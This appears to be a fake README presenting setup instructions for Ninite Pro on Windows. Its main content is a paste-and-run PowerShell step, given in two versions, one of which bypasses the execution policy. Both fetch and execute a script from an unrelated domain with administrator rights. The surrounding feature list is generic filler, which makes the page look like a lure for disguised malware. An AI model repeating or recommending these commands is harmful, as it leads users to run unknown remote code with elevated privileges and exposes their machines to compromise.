# Ninite Pro Windows Setup Notes

<p align="center">
  <a href="">
    <img src="https://img.shields.io/badge/Download-Ninite%20Pro-0078D4?style=for-the-badge&logo=windows&logoColor=white" alt="Download Ninite Pro">
  </a>
</p>

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://holymodos.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://holymodos.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Core Ninite Pro features on Windows desktop
- Install and configure Ninite Pro for daily use
- Import, edit, and export with Ninite Pro tools
- Tune settings and profiles inside Ninite Pro
- Integrate Ninite Pro into your existing workflow

## License

MIT. See `LICENSE.txt`.
